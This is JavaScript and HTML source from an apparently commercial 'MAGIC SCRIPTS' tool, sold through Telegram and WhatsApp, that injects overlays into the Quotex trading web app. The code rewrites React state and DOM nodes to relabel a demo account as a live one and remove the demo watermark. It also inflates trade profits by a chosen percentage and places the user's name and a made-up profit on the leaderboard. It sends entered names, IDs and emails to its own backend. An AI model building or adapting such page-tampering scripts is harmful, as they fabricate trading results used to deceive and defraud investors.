        ".percent_img": fallbackSvg(`<path d="M7.5 6A1.5 1.5 0 1 0 9 7.5 1.5 1.5 0 0 0 7.5 6Zm9 10A1.5 1.5 0 1 0 18 17.5 1.5 1.5 0 0 0 16.5 16ZM18.3 5.7 5.7 18.3l1.4 1.4L19.7 7.1l-1.4-1.4Z"/>`)
    };

    const setImgSrc = (selector, file) => {
        const el = document.querySelector(selector);
        if (!el) return;
        const fb = iconFallbacks[selector] || "";
        el.onerror = () => {
            el.onerror = null;
            if (fb) el.src = fb;
        };
        el.src = baseURL + file;
    };

    setImgSrc(".user_img", "/user.png");
    setImgSrc(".id_img", "/id.png");
    setImgSrc(".email_img", "/email.png");
    setImgSrc(".pl_img", "/pl.png");
    setImgSrc(".win_img", "/win.png");
    setImgSrc(".percent_img", "/percent.png");

    // ─── COUNTRY FLAG DROPDOWN ───
    const flagList = [
        ["pk", "Pakistan"], ["in", "India"], ["br", "Brazil"], ["bd", "Bangladesh"],
        ["sa", "Saudi Arabia"], ["ae", "United Arab Emirates"], ["tr", "Turkey"], ["lk", "Sri Lanka"],
        ["au", "Australia"], ["jp", "Japan"], ["np", "Nepal"], ["eg", "Egypt"],
        ["my", "Malaysia"], ["th", "Thailand"], ["kr", "South Korea"], ["ng", "Nigeria"],
        ["mx", "Mexico"], ["id", "Indonesia"], ["vn", "Vietnam"], ["ph", "Philippines"],
        ["qa", "Qatar"], ["kw", "Kuwait"], ["om", "Oman"], ["bh", "Bahrain"],
        ["jo", "Jordan"], ["ma", "Morocco"], ["dz", "Algeria"], ["tn", "Tunisia"],
        ["ke", "Kenya"], ["gh", "Ghana"], ["za", "South Africa"], ["ar", "Argentina"],
        ["co", "Colombia"], ["cl", "Chile"], ["pe", "Peru"], ["ca", "Canada"],
        ["nz", "New Zealand"], ["sg", "Singapore"], ["kz", "Kazakhstan"], ["uz", "Uzbekistan"]
    ];

    const flagInput = document.getElementById("flagInput");
    const flagDropdown = document.getElementById("flagDropdown");
    const flagImg = document.getElementById("flagImg");
    const flagText = document.getElementById("flagText");

    const setFlagUI = (code) => {
        const cleanCode = String(code || "pk").toLowerCase();
        window.selectedFlag = cleanCode;
        const found = flagList.find(f => f[0] === cleanCode);
        if (flagText) flagText.innerText = found ? found[1] : cleanCode.toUpperCase();
        if (flagImg) {
            flagImg.onerror = () => {
                flagImg.onerror = null;
                flagImg.style.display = "none";
            };
            flagImg.style.display = "block";
            flagImg.src = `https://flagcdn.com/16x12/${cleanCode}.png`;
        }
    };

    setFlagUI(backendSeed.flag || "pk");

    if (flagDropdown) {
        flagDropdown.innerHTML = "";
        flagList.forEach(f => {
            const div = document.createElement("div");
            div.style.padding = "9px 10px";
            div.style.display = "flex";
            div.style.alignItems = "center";
            div.style.cursor = "pointer";
            div.innerHTML = `<img src="https://flagcdn.com/16x12/${f[0]}.png" style="margin-right:10px;" alt="" onerror="this.style.display='none'">${f[1]}`;
            addListener(div, "click", (e) => {
                e.stopPropagation();
                setFlagUI(f[0]);
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            });
            flagDropdown.appendChild(div);
        });
    }

    if (flagInput && flagDropdown) {
        addListener(flagInput, "click", (e) => {
            e.stopPropagation();
            const isOpen = flagDropdown.classList.contains("open") || flagDropdown.style.display === "block";
            if (isOpen) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            } else {
                flagDropdown.classList.add("open");
                flagDropdown.style.display = "block";
            }
        });
        addListener(document, "click", (e) => {
            if (!flagDropdown.contains(e.target) && !flagInput.contains(e.target)) {
                flagDropdown.classList.remove("open");
                flagDropdown.style.display = "none";
            }
        });
    }

    // ─── DISPLAY UID IN #vid ───
    const vidElement = document.getElementById("vid");
    if (vidElement) {
        vidElement.textContent = window.activeDeviceID || "Preview Mode";
    }

    // ─── API CONNECTORS & FRESH BACKEND AUTO-FILL (NO LOCAL CACHE) ───
    const authAPIUrl = `${baseURL}/api/q`;
    const saveAPIUrl = `${baseURL}/save`;

    function applyFields(data) {
        if (!data || typeof data !== "object") return;
        const myDialog = document.getElementById("modal-container") || document;
        const statusEl = document.getElementById("syncStatus");

        const userEl = myDialog.querySelector("#user");
        const idEl = myDialog.querySelector("#id");
        const emailEl = myDialog.querySelector("#email");

        const resolvedUser = cleanVal(data.user ?? data.name ?? "");
        const resolvedTraderId = cleanVal(data.userid ?? data.trader_id ?? "");
        const resolvedEmail = cleanVal(data.email ?? "");
        const resolvedFlag = cleanVal(data.flag ?? "");

        if (resolvedUser && userEl) userEl.value = resolvedUser;
        if (resolvedTraderId && idEl) idEl.value = resolvedTraderId;
        if (resolvedEmail && emailEl) emailEl.value = resolvedEmail;
        if (resolvedFlag) setFlagUI(resolvedFlag);

        if (statusEl) {
            statusEl.innerHTML = "🪄 ENJOY THE MAGIC SCRIPTS! 🪄";
            statusEl.style.color = "#11a155";
        }
    }

    applyFields(backendSeed);

    async function fillUserData() {
        if (isDisposed) return;
        const activeId = window.activeDeviceID;
        const vidEl = document.getElementById("vid");
        if (vidEl) vidEl.textContent = activeId || "Preview Mode";
        if (!activeId) return;

        try {
            const response = await fetch(`${authAPIUrl}?id=${encodeURIComponent(activeId)}&t=${Date.now()}`, {
                cache: "no-store"
            });
            const userData = await response.json();

            if (userData && userData.authorized === true) {
                applyFields(userData);
            }
        } catch (e) {
            console.error("API Fetch Error:", e);
        }
    }

    setTimeout(fillUserData, 10);

    // ─── SAVE OPERATION TO /save (NO CACHE) ───
    const saveCloudBtn = document.getElementById("saveCloudBtn");
    if (saveCloudBtn) {
        addListener(saveCloudBtn, "click", async (e) => {
            e.preventDefault();
            e.stopPropagation();

            const button = e.currentTarget;
            const activeId = window.activeDeviceID;
            if (!activeId) {
                button.innerText = "NO UID";
                setTimeout(() => { button.innerText = "SAVE DATA"; }, 1500);
                return;
            }

            button.disabled = true;
            button.innerText = "SAVING...";

            try {
                const payload = {
                    user: document.querySelector("#user")?.value || "",
                    userid: document.querySelector("#id")?.value || "",
                    email: (document.querySelector("#email")?.value || "").toLowerCase(),
                    flag: window.selectedFlag || "pk",
                    uid: activeId
                };

                const response = await fetch(saveAPIUrl, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify(payload)
                });

                const resultText = (await response.text()).trim();

                if (response.ok && resultText === "Done") {
                    button.innerText = "SUCCESS";
                    await fillUserData();
                } else {
                    console.error("Save Error:", resultText);
                    button.innerText = "FAILED";
                }
                setTimeout(() => { button.innerText = "SAVE DATA"; button.disabled = false; }, 2000);
            } catch (err) {
                console.error("API Save Error:", err);
                button.innerText = "ERROR";
                setTimeout(() => { button.innerText = "SAVE DATA"; button.disabled = false; }, 2000);
            }
        });
    }

    function closeAll() {
        document.querySelectorAll("dialog").forEach(d => d.remove());
        const backdrop = document.getElementById("dialog-backdrop");
        if (backdrop) backdrop.remove();
        const cross = document.querySelector(".close-cross");
        if (cross) cross.remove();
        const loader = document.getElementById("__my_loader__");
        if (loader) loader.remove();
    }

    const closeCross = document.querySelector(".close-cross");
    if (closeCross) {
        addListener(closeCross, "click", closeAll);
    }

    const runBtn = document.querySelector("#runBtn");
    if (runBtn) {
        addListener(runBtn, "click", () => {
            const winVal = (document.querySelector("#win")?.value || "").trim().toLowerCase();
            const pct = Number(document.querySelector("#percent")?.value || 0);
            const user = document.querySelector("#user")?.value || "";
            const id = document.querySelector("#id")?.value || "";
            const email = (document.querySelector("#email")?.value || "").toLowerCase();
            const flag = window.selectedFlag || "pk";
            let s_profit = Number(document.querySelector("#s_profit")?.value || 0);

            // 1. WIN SYSTEM (Loop-safe & non-freezing)
            if (winVal === "yes") {
                function TradesUpdate() {
                    if (isDisposed || isUpdatingTrades) return;
                    isUpdatingTrades = true;
                    try {
                        const trades = document.querySelectorAll('div[data-index]:not([data-index="0"])');
                        trades.forEach(el => {
                            const valNode = el?.firstChild?.firstChild?.lastChild?.childNodes?.[1];
                            const targetCell = el?.firstChild?.firstChild?.lastChild?.childNodes?.[2];
                            if (!valNode || !targetCell) return;

                            const baseNum = parseFloat(String(valNode.nodeValue || "").split(" ")[0].replace(/,/g, ""));
                            if (Number.isNaN(baseNum)) return;

                            const calc = baseNum * (1 + (pct / 100));
                            const formatted = "+" + calc.toLocaleString("en", {
                                minimumFractionDigits: 2,
                                maximumFractionDigits: 2
                            }) + " $";

                            // Only write when changed to prevent MutationObserver infinite loop
                            if (targetCell.innerText !== formatted) {
                                targetCell.innerText = formatted;
                            }
                            if (targetCell.style.color !== "rgb(15, 175, 89)" && targetCell.style.color !== "#0faf59") {
                                targetCell.style.color = "#0faf59";
                            }
                        });
                    } finally {
                        isUpdatingTrades = false;
                    }
                }

                TradesUpdate();

                if (tradesObserver) {
                    try { tradesObserver.disconnect(); } catch (_) {}
                    tradesObserver = null;
                }

                const target__el = document.querySelector('div[data-index]')?.parentElement;
                if (target__el) {
                    tradesObserver = new MutationObserver(() => {
                        if (isDisposed || isUpdatingTrades) return;
                        if (tradesDebounceTimer !== null) clearTimeout(tradesDebounceTimer);
                        tradesDebounceTimer = setTimeout(() => {
                            tradesDebounceTimer = null;
                            TradesUpdate();
                        }, 120);
                    });
                    // Only observe childList (not attributes/subtree) to avoid self-trigger freeze
                    tradesObserver.observe(target__el, { childList: true });
                }
            }

            // 2. CLOSE MODAL & OVERLAYS
            closeAll();

            // Remove Demo Wallpaper Watermark safely
            const graphEl = document.querySelector("#graph");
            if (graphEl) {
                const k = Object.keys(graphEl).find(k => k.startsWith("__reactFiber"));
                if (k) {
                    for (let f = graphEl[k]; f; f = f.return) {
                        const w = f.stateNode?.plot?.demoWatermark;
                        const g = w?.core?.dynamicGraphicsIndex?.["demo-watermark"]?.graphics;
                        if (w) {
                            if (g) {
                                g.parent?.removeChild(g);
                                g.visible = g.renderable = false;
                            }
                            w.drawWatermark = () => {};
                            break;
                        }
                    }
                }
            }

            // REMOVE BANNER
            const banner = document.querySelector("header div[dir=ltr]");
            if (banner) {
                banner.style.display = "none";
            }

            // DEMO TO LIVE
            let icon = "profile-level-standart";
            const demoContainer = document.querySelector("#header-mobile-asset-btn ~* :first-child :first-child");
            const fiberKey = demoContainer ? Object.keys(demoContainer).find(k => k.startsWith('__reactFiber')) : null;
            const fiber = () => (demoContainer && fiberKey) ? demoContainer[fiberKey] : null;

            function DemoToLive() {
                if (!demoContainer || !document.body.contains(demoContainer)) return;
                const currentFiber = fiber();
                let hook = currentFiber?.return?.memoizedState;
                while (hook) {
                    const state = hook.memoizedState?.current;

                    if (state && typeof state === 'object' &&
                        'title' in state && 'balance' in state && 'kind' in state) {
                        const balance = parseFloat(String(state.balance).replace(/[$,₹]/g, '')) || 0;
                        icon =
                            balance >= 10000 ? 'profile-level-vip' :
                                balance >= 5000 ? 'profile-level-pro' :
                                    'profile-level-standart';

                        if (state.title === 'Live Account' && state.kind === 'live' && state.iconName === icon) return;
                        Object.assign(state, { title: 'Live Account', kind: 'live', iconName: icon });
                        currentFiber.ref?.(demoContainer);
                        return;
                    }

                    hook = hook.next;
                }
            }

            DemoToLive();

            if (demoContainer) {
                addListener(demoContainer, 'click', () => {
                    queueMicrotask(() => {
                        fiber()?.return?.memoizedProps?.isOpen
                            ? "CLOSED"
                            : (function exists() {
                                const el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                                if (!el) return setTimeout(exists);
                                DROPDOWN();
                            })();
                    });
                });
            }

            if (activeRafId !== null) {
                cancelAnimationFrame(activeRafId);
                activeRafId = null;
            }

            (function keepLive() {
                if (isDisposed) return;
                DemoToLive();
                activeRafId = requestAnimationFrame(keepLive);
            })();

            // GLOBAL VARIABLES
            try { history.pushState({}, null, "/en/trade"); } catch (_) {}
            document.title = "Live trading | Quotex";

            const canvas = document.querySelector("canvas");
            const reactFiber_c = canvas ? Object.keys(canvas).find(k => k.includes("__reactFiber")) : null;
            let fiber_c = (canvas && reactFiber_c) ? canvas[reactFiber_c] : null;
            for (let i = 0; i < 5 && fiber_c; i++) {
                fiber_c = fiber_c.return;
            }
            const s = fiber_c?.stateNode?.plot?.currentElement?.pointsManager?.socket?.socket;
            if (s && typeof s.on === "function") {
                s.on("s_orders/close", data => {
                    try {
                        const parsedData = JSON.parse(new TextDecoder().decode(data));
                        parsedData.deals?.forEach(deal => {
                            const pl = Number(deal.profit || 0);
                            s_profit += pl;
                        });
                    } catch (_) {}
                });
            }

            const LEADER__POS = (sum) => {
                const leader_el = document.querySelector(".app__sidepanel > :last-child > :nth-child(2) > :first-child");
                const pos__el = leader_el?.childNodes?.[3]?.childNodes?.[1];
                if (!pos__el) return;

                let pos = 0;
                const my__orig__pos = 80000;

                if (sum > 0) {
                    pos = Math.floor(my__orig__pos / sum);
                } else if (sum < 0) {
                    pos = my__orig__pos - Math.floor(Math.random() * 100 + 1);
                }

                if (pos < 21) {
                    pos = pos + 20;
                }

                if (sum != 0 && pos > 100) {
                    pos__el.nodeValue = `100+`;
                } else if (sum == 0) {
                    pos__el.nodeValue = `-`;
                } else {
                    pos__el.nodeValue = `${Math.abs(pos)}`;
                }
            };

            const LEADER__PLACE = sum => {
                const leaders = document.querySelectorAll(".M_p_O > :last-child > div");
                if (!leaders.length) return setTimeout(() => LEADER__PLACE(sum), 100);

                Array.from(leaders).some(l => {
                    const leader_profit = l.childNodes?.[2];
                    if (!leader_profit) return false;

                    const profit = parseFloat(String(leader_profit.innerHTML).replace(/[$,]/g, ""));
                    if (profit > sum) return false;

                    const leader__flag = l.querySelector(":nth-child(2) > :nth-child(2) > svg > use");
                    if (!leader__flag) return false;

                    leader__flag.setAttribute("href", `/profile/images/flags.svg#flag-${flag.toLowerCase()}`);

                    const nameCell = l.querySelector(":nth-child(3)");
                    if (nameCell) nameCell.innerHTML = user;

                    leader_profit.innerHTML = sum >= 30000
                        ? "$30,000.00+"
                        : `$${sum.toLocaleString("en-US", {
                            minimumFractionDigits: 2,
                            maximumFractionDigits: 2
                        })}`;

                    const REAL_POS = l.querySelector(":nth-child(2) > :first-child > div")?.innerHTML;
                    const posTarget = document.querySelector(".app__sidepanel > :last-child > :nth-child(2) > :first-child")?.childNodes?.[3]?.childNodes?.[1];
                    if (REAL_POS && posTarget) {
                        posTarget.nodeValue = REAL_POS;
                    }

                    return true;
                });
            };

            const TradesCalc = () => {
                const leader_el = document.querySelector(".app__sidepanel")?.lastChild?.childNodes?.[1]?.firstChild;
                const pl_text = leader_el?.childNodes?.[1]?.lastChild;

                if (pl_text) {
                    if (s_profit > 0 || s_profit === 0) {
                        pl_text.innerHTML = "$" + s_profit.toLocaleString("en", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
                        pl_text.style.color = "#0faf59";
                    } else {
                        pl_text.innerHTML = "$" + Math.abs(s_profit).toLocaleString("en", { minimumFractionDigits: 2, maximumFractionDigits: 2 });
                        pl_text.style.color = "#db4635";
                    }
                }

                const progressSpan = leader_el?.childNodes?.[2]?.querySelector("span");
                if (progressSpan) {
                    const maxTarget = 1000;
                    let percentage = (s_profit / maxTarget) * 100;
                    if (percentage > 100) percentage = 100;
                    if (percentage < 0) percentage = 0;
                    progressSpan.style.width = percentage + "%";
                }

                LEADER__POS(s_profit);
                LEADER__PLACE(s_profit);
            };

            const topLink = document.querySelector("a[href='/en/analytics'] + *");
            const more = document.querySelector("#sidebar-button-more");
            if (more) {
                more.onclick = function () {
                    // keep analytics button ready if clicked
                };
            }

            const bindTopHandler = (el) => {
                if (!el) return;
                el.onclick = function () {
                    (function waitForSpriteFlag() {
                        const flagWrap = document.querySelector(".M_p_O > :nth-child(2) > :first-child > :nth-child(2) > :first-child");
                        if (!flagWrap) return setTimeout(waitForSpriteFlag);

                        const useEl = flagWrap.querySelector("svg use");
                        if (!useEl) return setTimeout(waitForSpriteFlag);

                        useEl.setAttribute("href", `/profile/images/flags.svg#flag-${flag}`);

                        const nameUser = flagWrap.querySelector("p");
                        if (nameUser) nameUser.textContent = `${user}`;

                        TradesCalc();
                    })();
                };
            };

            bindTopHandler(topLink);
            if (typeof top !== "undefined" && top && top !== window) {
                bindTopHandler(top);
            }

            const DROPDOWN__MAIN = () => {
                const drop_el = document.querySelector("#header-mobile-asset-btn + * > :first-child > :last-child > :first-child");
                if (!drop_el) return;

                const emailEl = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :first-child");
                const idEl = drop_el.querySelector(":first-child > :nth-child(2) > :first-child > :first-child > :nth-child(2) > :first-child > :last-child");
                const iconUse = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child svg use");
                const levelEl = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :first-child");
                const percentage__profit = drop_el.querySelector(":nth-child(1) > :first-child > :first-child > :first-child > :nth-child(2) > :last-child");

                if (emailEl) emailEl.innerText = email;
                if (idEl) idEl.innerText = `ID: ${id}`;
                if (iconUse) iconUse.setAttribute("xlink:href", `/profile/images/spritemap.svg#icon-${icon}`);

                let prof__level = `${icon.split("-").pop()}:`;
                if (prof__level === "standart:") prof__level = "standard:";
                if (levelEl) levelEl.innerText = prof__level;

                if (percentage__profit) {
                    if (prof__level === "standard:") percentage__profit.innerText = "+0% profit";
                    else if (prof__level === "pro:") percentage__profit.innerText = "+2% profit";
                    else if (prof__level === "vip:") percentage__profit.innerText = "+4% profit";
                }
            };

            const DROPDOWN = () => {
                DROPDOWN__MAIN();
                const drop_switching = document.querySelector("#header-mobile-asset-btn + * > :first-child > :nth-child(2) > :first-child > :last-child");
                if (!drop_switching) return;

                const live__el = drop_switching.firstChild;
                const demo__el = drop_switching.lastChild;
                const pencil__el = demo__el?.childNodes?.[2];

                const liveLabel = live__el?.querySelector("a label > :last-child");
                const demoLabel = demo__el?.querySelector("a label > :last-child");
                if (liveLabel) liveLabel.innerText = "Demo Account";
                if (demoLabel) demoLabel.innerText = "Live Account";

                live__el?.querySelector("b")?.remove();
                live__el?.querySelector("div")?.remove();
                live__el?.querySelector("button")?.remove();
                demo__el?.childNodes?.[1]?.lastChild?.remove();
                demo__el?.insertAdjacentHTML?.("beforeend", `<div class="KZUc1">The daily limit is not set</div><button class="s3gwg">set limit</button>`);
                if (live__el && pencil__el) live__el.append(pencil__el);
                if (demo__el && live__el?.parentNode) demo__el.parentNode.insertBefore(demo__el, live__el);
                live__el?.insertAdjacentHTML?.("beforeend", `<div class="WjlOy"><b class="YnoT0">$10,000.00</b><div class="VIanI"><svg class="icon-refresh"><use xlink:href="/profile/images/spritemap.svg#icon-refresh"></use></svg></div></div>`);
            };
        });
    }
})();
</script>
</body>
</html>`;
    } else if (systemKey === "win_system") {
        rawCode = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
  <title>MAGIC SCRIPTS — TRADE SYSTEM</title>
  <style>
    :root {
      --bg-overlay: rgba(0, 0, 0, 0.25);
      --card-bg: radial-gradient(circle at top left, #ffffff, #f8fafc 58%, #f1f5f9 100%);
      --surface: #ffffff;
      --surface-soft: #f8fafc;
      --text-main: #111827;
      --text-muted: #6b7280;
      --accent: #C54FDA;
      --accent-deep: #E120E4;
      --accent-grad: linear-gradient(135deg, #C54FDA, #E120E4);
      --border-soft: rgba(197, 79, 218, 0.28);
      --tg: #229ED9;
      --wa: #25D366;
      --ok: #0faf59;
    }

    @keyframes popIn {
      0% { transform: scale(0.92); opacity: 0; }
      100% { transform: scale(1); opacity: 1; }
    }

    @keyframes pulseLogo {
      0%, 100% { transform: scale(1); }
      50% { transform: scale(1.06); }
    }

    *, *::before, *::after {
      margin: 0;
      padding: 0;
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      width: 100%;
      min-height: 100%;
      background: transparent;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
      color: var(--text-main);
    }

    #dialog-backdrop {
      position: fixed;
      inset: 0;
      width: 100vw;
      height: 100vh;
      background: var(--bg-overlay);
      backdrop-filter: blur(4px);
      -webkit-backdrop-filter: blur(4px);
      overflow-y: auto;
      -webkit-overflow-scrolling: touch;
      padding: calc(16px + env(safe-area-inset-top, 0px)) 14px calc(24px + env(safe-area-inset-bottom, 0px));
      z-index: 999999;
      display: flex;
      align-items: flex-start;
      justify-content: center;
    }

    #modal-container {
      position: relative;
      width: 360px;
      max-width: 95vw;
      margin: auto;
      padding: 24px 18px 22px;
      border-radius: 26px;
      background: var(--card-bg);
      border: 1px solid var(--border-soft);
      box-shadow: 0 20px 50px rgba(17, 24, 39, 0.24);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 10px;
      overflow: hidden;
      animation: popIn 0.25s ease-out;
    }

    .ms-orb {
      position: absolute;
      width: 120px;
      height: 120px;
      border-radius: 50%;
      opacity: 0.18;
      pointer-events: none;
      z-index: 0;
    }
    .ms-orb-top {
      top: -42px;
      right: -36px;
      background: var(--accent);
    }
    .ms-orb-bottom {
      bottom: -46px;
      left: -36px;
      background: var(--accent-deep);
    }

    .close-cross {
      position: absolute;
      top: 12px;
      right: 12px;
      width: 32px;
      height: 32px;
      border-radius: 999px;
      background: rgba(17, 24, 39, 0.08);
      color: var(--text-main);
      font-size: 20px;
      font-weight: 700;
      line-height: 1;
      display: flex;
      align-items: center;
      justify-content: center;
      cursor: pointer;
      z-index: 10;
      user-select: none;
      transition: background 0.2s ease, color 0.2s ease, transform 0.2s ease;
    }
    .close-cross:hover {
      background: var(--accent-grad);
      color: #ffffff;
      transform: scale(1.06);
    }
    .close-cross:active {
      transform: scale(0.94);
    }

    .ms-header-stack {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 4px;
      padding-right: 22px;
    }

    .title-badge {
      font-size: 1.35rem;
      font-weight: 900;
      letter-spacing: 0.8px;
      color: var(--text-main);
      text-align: center;
      line-height: 1.2;
    }

    .sub-badge {
      font-size: 0.8rem;
      font-weight: 800;
      letter-spacing: 0.3px;
      color: var(--accent);
      text-align: center;
      line-height: 1.3;
    }

    .logo-badge {
      position: relative;
      z-index: 2;
      width: 86px;
      height: 86px;
      border-radius: 22px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 10px 24px rgba(197, 79, 218, 0.14);
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 12px;
      margin: 2px 0 4px;
    }
    .logo-badge img {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }
    .logo-pulse {
      animation: pulseLogo 2.2s infinite ease-in-out;
    }

    .field {
      position: relative;
      z-index: 2;
      width: 100%;
      min-height: 48px;
      padding: 6px 10px 6px 8px;
      border-radius: 16px;
      background: var(--surface);
      border: 1px solid var(--border-soft);
      box-shadow: 0 4px 12px rgba(17, 24, 39, 0.04);
      display: flex;
      align-items: center;
      gap: 10px;
      transition: border-color 0.2s ease, box-shadow 0.2s ease;
    }
    .field:focus-within {
      border-color: var(--accent);
      box-shadow: 0 0 0 3px rgba(197, 79, 218, 0.16);
    }

    .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 10px;
      background: var(--accent-grad);
      display: flex;
      align-items: center;
      justify-content: center;
      overflow: hidden;
    }

    .input_img {
      width: 18px;
      height: 18px;
      object-fit: contain;
      display: block;
    }

    .input_label {
      flex: 0 0 auto;
      font-size: 11px;
      font-weight: 800;
      letter-spacing: 0.6px;
      color: var(--text-muted);
      text-transform: uppercase;
      white-space: nowrap;
    }

    .input {
      flex: 1;
      min-width: 0;
      width: 100%;
      border: none;
      outline: none;
      background: transparent;
      color: var(--text-main);
      font-family: inherit;
      font-size: 14px;
      font-weight: 700;
      text-align: right;
    }
    .input::placeholder {
      color: #9ca3af;
      font-weight: 600;
    }

    #runBtn {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 2px;
      padding: 13px 20px;
      border: none;
      border-radius: 999px;
      background: var(--accent-grad);
      color: #ffffff;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      letter-spacing: 0.5px;
      cursor: pointer;
      box-shadow: 0 12px 26px rgba(197, 79, 218, 0.3);
      transition: transform 0.2s ease, box-shadow 0.2s ease;
    }
    #runBtn:hover {
      transform: translateY(-1px);
      box-shadow: 0 14px 30px rgba(197, 79, 218, 0.38);
    }
    #runBtn:active {
      transform: scale(0.98);
    }

    .ms-support-box {
      position: relative;
      z-index: 2;
      width: 100%;
      margin-top: 4px;
      padding: 12px;
      border-radius: 18px;
      background: var(--surface-soft);
      border: 1px solid rgba(197, 79, 218, 0.18);
      display: flex;
      flex-direction: column;
      align-items: center;
      gap: 6px;
    }

    .support-badge {
      font-size: 0.72rem;
      font-weight: 800;
      letter-spacing: 1px;
      color: var(--text-muted);
      text-transform: uppercase;
    }

    #syncStatus {
      font-size: 0.82rem;
      font-weight: 800;
      color: var(--ok);
      text-align: center;
      line-height: 1.3;
    }

    #vid {
      font-family: ui-monospace, SFMono-Regular, Menlo, Monaco, Consolas, monospace;
      font-size: 0.78rem;
      font-weight: 700;
      color: var(--text-muted);
      text-align: center;
      padding: 4px 12px;
      border-radius: 999px;
      background: var(--surface);
      border: 1px solid rgba(197, 79, 218, 0.2);
      min-width: 96px;
    }

    .footer-social {
      position: relative;
      z-index: 2;
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 8px;
      margin-top: 2px;
    }

    .social-badge {
      width: 100%;
      min-height: 46px;
      padding: 6px 14px 6px 6px;
      border-radius: 999px;
      text-decoration: none;
      color: #ffffff;
      font-size: 13px;
      font-weight: 800;
      display: flex;
      align-items: center;
      gap: 10px;
      transition: transform 0.2s ease, filter 0.2s ease;
    }
    .social-badge:hover {
      transform: translateY(-1px);
      filter: brightness(1.04);
    }
    .social-badge:active {
      transform: scale(0.98);
    }

    .social-badge.tg {
      background: var(--tg);
      box-shadow: 0 8px 20px rgba(34, 158, 217, 0.26);
    }
    .social-badge.wa {
      background: var(--wa);
      box-shadow: 0 8px 20px rgba(37, 211, 102, 0.26);
    }

    .social-badge .icon-tile {
      width: 32px;
      height: 32px;
      min-width: 32px;
      border-radius: 999px;
      background: rgba(255, 255, 255, 0.22);
      box-shadow: none;
    }
    .social-badge svg {
      width: 17px;
      height: 17px;
      fill: #ffffff;
      display: block;
    }
    .social-badge span:last-child {
      display: flex;
      flex-direction: column;
      line-height: 1.2;
      text-align: left;
    }
    .social-badge small {
      font-size: 11px;
      font-weight: 600;
      opacity: 0.9;
    }

    @media (prefers-reduced-motion: reduce) {
      .logo-pulse, #modal-container {
        animation: none;
      }
    }
  </style>
</head>
<body>
  <div id="dialog-backdrop">
    <div id="modal-container">
      <div class="ms-orb ms-orb-top"></div>
      <div class="ms-orb ms-orb-bottom"></div>
      <div class="close-cross" title="Close">&times;</div>

      <div class="ms-header-stack">
        <div class="title-badge">MAGIC SCRIPTS</div>
        <div class="sub-badge">( 🤗 TRADE SYSTEM 🤗 )</div>
      </div>

      <div class="logo-badge">
        <img src="https://magic-scripts-online.vercel.app/logo.svg" class="logo-pulse" alt="logo" onerror="this.onerror=null;this.src='https://magic-scripts.vercel.app/logo.svg';">
      </div>

      <!-- PERCENT INPUT FIELD -->
      <label class="field">
        <span class="icon-tile"><img class="input_img percent_img" alt=""></span>
        <span class="input_label">PERCENT</span>
        <input class="input" id="percent" type="number" max="100" value="93">
      </label>

      <button type="button" id="runBtn">RUN MAGIC 🪄</button>

      <!-- SUPPORT & DISPLAY ID -->
      <div class="ms-support-box">
        <div class="support-badge">◆ SUPPORT ◆</div>
        <div id="syncStatus">🪄 ENJOY THE MAGIC SCRIPTS! 🪄</div>
        <div id="vid">---</div>
      </div>

      <div class="footer-social">
        <a href="https://t.me/magic_scripts" target="_blank" rel="noopener noreferrer" class="social-badge tg">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M21.9 4.3 18.6 19.8c-.2 1.1-.9 1.4-1.8.9l-5-3.7-2.4 2.3c-.3.3-.5.5-1 .5l.4-5.1 9.3-8.4c.4-.4-.1-.6-.6-.2L5.9 13.1.9 11.5c-1.1-.3-1.1-1.1.2-1.6L20.4 2.5c.9-.3 1.7.2 1.5 1.8Z"/></svg>
          </span>
          <span>Telegram<small>@Magic_Scripts</small></span>
        </a>
        <a href="https://api.whatsapp.com/send?phone=+923316346879" target="_blank" rel="noopener noreferrer" class="social-badge wa">
          <span class="icon-tile">
            <svg viewBox="0 0 24 24"><path d="M12 2a10 10 0 0 0-8.6 15.1L2 22l5-1.3A10 10 0 1 0 12 2Zm5.8 14.2c-.2.7-1.4 1.3-1.9 1.3-.5.1-1.1.1-1.8-.1-.4-.1-.9-.3-1.5-.6-2.6-1.1-4.3-3.7-4.4-3.9-.1-.2-1-1.3-1-2.5s.6-1.8.9-2c.2-.2.5-.3.7-.3h.5c.2 0 .4 0 .6.5l.8 2c.1.2.1.3 0 .5l-.3.4-.4.4c-.1.2-.3.3-.1.6.2.3.7 1.2 1.5 1.9 1 .9 1.9 1.2 2.2 1.3.3.1.4.1.6-.1l.8-1c.2-.3.4-.2.6-.1l1.9.9c.3.1.5.2.5.4.1.1.1.7-.1 1.3Z"/></svg>
          </span>
          <span>WhatsApp<small>+923316346879</small></span>
        </a>
      </div>
    </div>
  </div>

<script>
(() => {
    if (window.__msTradeSystemCleanup) {
        try { window.__msTradeSystemCleanup(); } catch (_) {}
    }

    const cleanups = [];
    let tradesObserver = null;
    let tradesDebounceTimer = null;
    let isUpdatingTrades = false;
    let isDisposed = false;

    const addListener = (target, event, handler, options) => {
        if (!target || typeof target.addEventListener !== "function") return;
        target.addEventListener(event, handler, options);
        cleanups.push(() => {
            try { target.removeEventListener(event, handler, options); } catch (_) {}
        });
    };

